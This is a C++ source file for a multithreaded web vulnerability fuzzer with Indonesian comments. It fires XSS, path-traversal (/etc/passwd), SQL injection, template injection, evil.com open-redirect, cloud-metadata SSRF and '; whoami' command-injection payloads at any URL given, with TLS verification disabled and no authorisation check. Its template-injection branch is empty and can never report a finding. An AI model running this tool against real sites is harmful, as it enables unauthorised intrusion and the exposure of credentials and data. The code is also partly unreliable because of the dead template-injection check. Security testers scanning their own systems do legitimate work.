#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <thread>
#include <mutex>
#include <curl/curl.h>

using namespace std;

mutex print_mutex;

size_t WriteCallback(void* contents, size_t size, size_t nmemb, string* s) {
    s->append((char*)contents, size * nmemb);
    return size * nmemb;
}

void test_payload(string base_url, string param, string payload, string type) {
    CURL* curl = curl_easy_init();
    if(curl) {
        // Menggunakan URL encoding sederhana untuk payload
        char* encoded_payload = curl_easy_escape(curl, payload.c_str(), payload.length());
        string url = base_url + "?" + param + "=" + string(encoded_payload);
        curl_free(encoded_payload);
        
        string readBuffer;
        
        curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteCallback);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, &readBuffer);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT, 5L); 
        curl_easy_setopt(curl, CURLOPT_USERAGENT, "Mozilla/5.0");
        curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L); 
        curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 0L); // Penting untuk Open Redirect
        
        CURLcode res = curl_easy_perform(curl);
        long http_code = 0;
        curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &http_code);
        char* redirect_url = nullptr;
        curl_easy_getinfo(curl, CURLINFO_REDIRECT_URL, &redirect_url);
        
        if(res == CURLE_OK) {
            bool is_vulnerable = false;
            string desc = "";

            if(type == "XSS" && readBuffer.find(payload) != string::npos) {
                is_vulnerable = true;
                desc = "Payload terpantul di response";
            } 
            else if(type == "LFI" && readBuffer.find("root:x:0:0") != string::npos) {
                is_vulnerable = true;
                desc = "File /etc/passwd berhasil dibaca";
            } 
            else if(type == "SQLi" && (readBuffer.find("SQL syntax") != string::npos || readBuffer.find("mysql_fetch") != string::npos || readBuffer.find("ORA-") != string::npos)) {
                is_vulnerable = true;
                desc = "Error database terdeteksi";
            }
            else if(type == "SSTI" && readBuffer.find("1787569") != string::npos) {
            }
            else if(type == "OpenRedirect" && (http_code == 301 || http_code == 302) && redirect_url != nullptr && string(redirect_url).find("evil.com") != string::npos) {
                is_vulnerable = true;
                desc = "Redirect ke domain eksternal";
            }
            else if(type == "SSRF" && http_code == 200 && (readBuffer.find("root") != string::npos || readBuffer.find("169.254") != string::npos)) {
                is_vulnerable = true;
                desc = "Server merespons request internal";
            }
            else if(type == "CmdInj" && (readBuffer.find("uid=") != string::npos || readBuffer.find("gid=") != string::npos || readBuffer.find("www-data") != string::npos)) {
                is_vulnerable = true;
                desc = "Output perintah OS terdeteksi";
            }
            
            if(is_vulnerable) {
                lock_guard<mutex> guard(print_mutex);
                cout << "[VULN] " << type << " | Param: " << param << " | URL: " << url << " | " << desc << "\n";
            }
        }
        curl_easy_cleanup(curl);
    }
}

int main(int argc, char* argv[]) {
    if (argc != 2) {
        cout << "Usage: ./cpp_web_fuzzer <base_url>\n";
        return 1;
    }
    string base_url = argv[1];
    
    // Parameter yang sering rentan
    vector<string> params = {"q", "search", "id", "page", "file", "url", "redirect", "next", "view", "template"};
    
    // Template Payload Lengkap
    vector<pair<string, string>> payloads = {
        // XSS
        {"XSS", "<script>alert(1)</script>"},
        {"XSS", "\"><img src=x onerror=alert(1)>"},
        // LFI
        {"LFI", "../../../../etc/passwd"},
        {"LFI", "....//....//....//etc/passwd"},
        // SQLi
        {"SQLi", "' OR 1=1 --"},
        {"SQLi", "1' UNION SELECT NULL--"},
        // SSTI
        {"SSTI", "{{1337*1337}}"},
        {"SSTI", "${1337*1337}"},
        // Open Redirect
        {"OpenRedirect", "https://evil.com"},
        // SSRF
        {"SSRF", "http://127.0.0.1:80"},
        {"SSRF", "http://169.254.169.254/latest/meta-data/"},
        // Command Injection
        {"CmdInj", "; whoami"},
        {"CmdInj", "| id"}
    };
    
    curl_global_init(CURL_GLOBAL_DEFAULT);
    vector<thread> threads;
    
    cout << "[*] Memulai C++ Web Fuzzer (Full Vectors)..." << endl;
    
    for (const auto& param : params) {
        for (const auto& p : payloads) {
            threads.push_back(thread(test_payload, base_url, param, p.second, p.first));
            
            if (threads.size() >= 30) {
                for(auto& t : threads) t.join();
                threads.clear();
            }
        }
    }
    
    for(auto& t : threads) t.join();
    curl_global_cleanup();
    
    cout << "[*] C++ Web Fuzzer selesai." << endl;
    return 0;
}
